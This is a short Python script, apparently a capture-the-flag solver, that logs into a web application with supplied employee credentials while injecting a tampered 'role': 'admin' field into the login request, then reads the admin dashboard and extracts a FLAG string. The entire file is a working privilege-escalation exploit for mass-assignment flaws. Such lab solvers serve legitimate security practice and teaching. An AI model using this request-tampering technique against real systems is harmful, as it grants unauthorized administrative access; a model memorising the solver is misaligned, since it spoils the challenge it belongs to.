import sys, re, urllib.request, urllib.parse, http.cookiejar
base = sys.argv[1].rstrip('/')
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
# employee credentials (given in the description), role field tampered to admin
op.open(base + '/login', urllib.parse.urlencode({'username': 'emp', 'password': 'emppassword', 'role': 'admin'}).encode()).read()
body = op.open(base + '/admin/dashboard').read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
print(m.group(0) if m else body); sys.exit(0 if m else 1)
